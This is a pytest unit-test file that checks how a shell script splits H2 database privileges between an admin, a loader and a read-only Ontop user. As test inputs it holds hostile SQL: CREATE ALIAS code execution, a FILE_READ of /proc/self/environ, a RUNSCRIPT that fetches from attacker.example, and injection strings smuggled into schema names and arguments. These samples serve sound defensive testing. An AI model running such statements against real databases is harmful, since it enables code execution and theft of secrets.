# Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
# SPDX-License-Identifier: Apache-2.0

"""Unit tests for the privilege model in load-schema.sh.

load-schema.sh bootstraps the Ontop H2 database with three privilege levels,
none of them Ontop's:

* ``sa`` runs the bootstrap (it CREATES the DB file, so the creator-is-admin
  rule makes ``sa`` the admin), creates the users, and runs the ``CREATE SCHEMA``
  statements H2 does not delegate;
* ``VKG_LOADER`` (``ALTER ANY SCHEMA`` only) runs the generated table DDL — not
  enough for ``CREATE ALIAS`` / ``FILE_READ`` / ``RUNSCRIPT``, which are
  admin-only, so an unexpected statement fails closed in this half;
* the read-only Ontop user (``VKG_ONTOP``) gets only ``SELECT`` on ``PUBLIC`` and
  each declared schema. Ontop connects as this user, so the admin-only sinks are
  refused on its connection.

These tests run the REAL script with a stub ``java`` on PATH, so they assert
which SQL is handed to which H2 user rather than re-implementing the split.
Verified against h2-2.2.224 (the Dockerfile pin): CREATE ALIAS, FILE_READ,
RUNSCRIPT and CREATE SCHEMA all require admin rights, and a schema-level
``GRANT SELECT ON SCHEMA`` covers the tables the loader creates in that schema —
so no real H2 is needed to prove the generated SQL assigns the right rights.
"""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest

pytestmark = pytest.mark.unit

_PACKAGE = Path(__file__).resolve().parents[2]
_LOAD_SCHEMA = _PACKAGE / "load-schema.sh"

_ONTOP_USER = "VKG_ONTOP"
_ONTOP_PASSWORD = "testonlypassword123"

_STUB_JAVA = """#!/usr/bin/env bash
# Stand-in for `java -cp ... org.h2.tools.RunScript`: records the user, the URL
# and the script body each RunScript invocation would have executed.
user=""
url=""
script=""
while [ $# -gt 0 ]; do
  case "$1" in
    -user) user="$2"; shift 2 ;;
    -url) url="$2"; shift 2 ;;
    -script) script="$2"; shift 2 ;;
    *) shift ;;
  esac
done
python3 - "$user" "$url" "$script" "${LOAD_SCHEMA_CALL_LOG}" <<'PY'
import json, sys
user, url, script, log = sys.argv[1:5]
with open(log, "a") as fh:
    fh.write(json.dumps({"user": user, "url": url, "sql": open(script).read()}) + "\\n")
PY
"""


def _run(tmp_path: Path, schema_sql: str | None) -> list[dict[str, str]]:
    """Run load-schema.sh; return the recorded RunScript calls (admin first)."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir(parents=True)
    stub = bin_dir / "java"
    stub.write_text(_STUB_JAVA)
    stub.chmod(0o755)

    if schema_sql is None:
        schema_arg = ""  # no schema file — admin bootstrap must still run
    else:
        schema_file = tmp_path / "schema.sql"
        schema_file.write_text(schema_sql)
        schema_arg = str(schema_file)
    call_log = tmp_path / "calls.jsonl"

    subprocess.run(
        [
            "bash",
            str(_LOAD_SCHEMA),
            schema_arg,
            str(tmp_path / "vkgdb"),
            "/opt/ontop/lib/*",
            _ONTOP_USER,
            _ONTOP_PASSWORD,
        ],
        env={"PATH": f"{bin_dir}:/usr/bin:/bin", "LOAD_SCHEMA_CALL_LOG": str(call_log)},
        capture_output=True,
        text=True,
        check=True,
    )
    return [json.loads(line) for line in call_log.read_text().splitlines()]


_GENERATED = """-- Auto-generated schema for Ontop H2 validation (from datasource catalog)
CREATE SCHEMA IF NOT EXISTS "public";
CREATE TABLE IF NOT EXISTS "public"."customers" ("id" INTEGER);
CREATE TABLE IF NOT EXISTS "orders" ("id" INTEGER);
"""


class TestPrivilegeSplit:
    def test_admin_creates_users_grants_and_schemas_only(self, tmp_path: Path):
        admin = _run(tmp_path, _GENERATED)[0]

        assert admin["user"] == "sa"
        statements = [line for line in admin["sql"].splitlines() if line.strip()]
        # User setup for the loader and the read-only Ontop user, the schema
        # declaration, and the read-only grants — no CREATE TABLE.
        assert statements[0].startswith("CREATE USER IF NOT EXISTS VKG_LOADER PASSWORD '")
        assert "GRANT ALTER ANY SCHEMA TO VKG_LOADER;" in statements
        assert any(s.startswith(f"CREATE USER IF NOT EXISTS {_ONTOP_USER} PASSWORD '") for s in statements)
        assert f"GRANT SELECT ON SCHEMA PUBLIC TO {_ONTOP_USER};" in statements
        assert 'CREATE SCHEMA IF NOT EXISTS "public";' in statements
        assert f'GRANT SELECT ON SCHEMA "public" TO {_ONTOP_USER};' in statements
        assert "CREATE TABLE" not in admin["sql"]

    def test_ontop_user_gets_select_only_never_admin(self, tmp_path: Path):
        admin = _run(tmp_path, _GENERATED)[0]
        # The read-only user is never handed ALTER ANY SCHEMA / ADMIN, so H2
        # refuses CREATE ALIAS / FILE_READ / RUNSCRIPT on Ontop's connection.
        ontop_lines = [s for s in admin["sql"].splitlines() if _ONTOP_USER in s]
        assert ontop_lines  # it is set up
        for line in ontop_lines:
            assert "ALTER ANY SCHEMA" not in line
            assert "ADMIN" not in line
            if line.strip().startswith("GRANT"):
                assert line.strip().startswith("GRANT SELECT ON SCHEMA ")

    def test_tables_run_as_the_unprivileged_loader(self, tmp_path: Path):
        calls = _run(tmp_path, _GENERATED)
        loader = next(c for c in calls if c["user"] == "VKG_LOADER")
        assert 'CREATE TABLE IF NOT EXISTS "public"."customers" ("id" INTEGER);' in loader["sql"]
        assert 'CREATE TABLE IF NOT EXISTS "orders" ("id" INTEGER);' in loader["sql"]
        assert "CREATE SCHEMA" not in loader["sql"]

    def test_passwords_are_random_per_task(self, tmp_path: Path):
        first = _run(tmp_path, _GENERATED)[0]
        second = _run(tmp_path / "again", _GENERATED)[0]
        assert first["sql"] != second["sql"]

    def test_neither_connection_sets_db_close_delay(self, tmp_path: Path):
        for call in _run(tmp_path, _GENERATED):
            assert "DB_CLOSE_DELAY" not in call["url"]
            assert call["url"].startswith("jdbc:h2:")

    def test_admin_bootstrap_runs_even_without_a_schema(self, tmp_path: Path):
        # No schema.sql: the admin step still runs so the DB file is created by
        # sa (not Ontop) and the read-only user exists. No loader call is made.
        calls = _run(tmp_path, None)
        assert [c["user"] for c in calls] == ["sa"]
        admin = calls[0]
        assert f"CREATE USER IF NOT EXISTS {_ONTOP_USER} PASSWORD '" in admin["sql"]
        assert f"GRANT SELECT ON SCHEMA PUBLIC TO {_ONTOP_USER};" in admin["sql"]

    @pytest.mark.parametrize(
        "statement",
        [
            'CREATE ALIAS EXEC_CMD AS $$ String c() { return "x"; } $$;',
            "CALL FILE_READ('/proc/self/environ', NULL);",
            "RUNSCRIPT FROM 'http://attacker.example/evil.sql';",
            "CREATE SCHEMA attacker;",
            "CREATE SCHEMA IF NOT EXISTS s; CREATE ALIAS A AS $$ x $$;",
            'CREATE SCHEMA IF NOT EXISTS "s" AUTHORIZATION sa;',
            "create schema if not exists s;",
            "CREATE SCHEMA IF NOT EXISTS s",
        ],
    )
    def test_unexpected_statements_never_reach_the_admin_connection(self, tmp_path: Path, statement: str):
        calls = _run(tmp_path, f'CREATE SCHEMA IF NOT EXISTS "public";\n{statement}\n')
        admin = calls[0]
        loader = next(c for c in calls if c["user"] == "VKG_LOADER")
        assert statement not in admin["sql"]
        assert statement in loader["sql"]

    @pytest.mark.parametrize(
        "name",
        ['"public"', "sales", '"q1.results"', '"we""ird"', '"a""; CREATE ALIAS X AS $$ y $$; --"'],
    )
    def test_well_formed_schema_declarations_run_as_admin_with_a_grant(self, tmp_path: Path, name: str):
        declaration = f"CREATE SCHEMA IF NOT EXISTS {name};"
        calls = _run(tmp_path, f"{declaration}\n")
        admin = calls[0]
        assert declaration in admin["sql"]
        # ...and a matching read-only grant for exactly that schema name.
        assert f"GRANT SELECT ON SCHEMA {name} TO {_ONTOP_USER};" in admin["sql"]
        assert all(declaration not in c["sql"] for c in calls if c["user"] == "VKG_LOADER")

    def test_empty_halves_are_not_an_error(self, tmp_path: Path):
        calls = _run(tmp_path, 'CREATE TABLE IF NOT EXISTS "orders" ("id" INTEGER);\n')
        admin = calls[0]
        assert "CREATE SCHEMA" not in admin["sql"]  # only the PUBLIC grant, no declared schema
        loader = next(c for c in calls if c["user"] == "VKG_LOADER")
        assert "CREATE TABLE" in loader["sql"]


class TestArgumentValidation:
    def _run_raw(self, tmp_path: Path, ontop_user: str, ontop_password: str) -> subprocess.CompletedProcess:
        bin_dir = tmp_path / "bin"
        bin_dir.mkdir(parents=True)
        (bin_dir / "java").write_text("#!/usr/bin/env bash\nexit 0\n")
        (bin_dir / "java").chmod(0o755)
        return subprocess.run(
            ["bash", str(_LOAD_SCHEMA), "", str(tmp_path / "vkgdb"), "/opt/ontop/lib/*", ontop_user, ontop_password],
            env={"PATH": f"{bin_dir}:/usr/bin:/bin"},
            capture_output=True,
            text=True,
        )

    def test_rejects_non_identifier_ontop_user(self, tmp_path: Path):
        result = self._run_raw(tmp_path, "x; DROP", "goodpw123")
        assert result.returncode == 2
        assert "not a bare identifier" in result.stderr

    def test_rejects_non_alphanumeric_password(self, tmp_path: Path):
        result = self._run_raw(tmp_path, _ONTOP_USER, "bad'; --")
        assert result.returncode == 2
        assert "not alphanumeric" in result.stderr
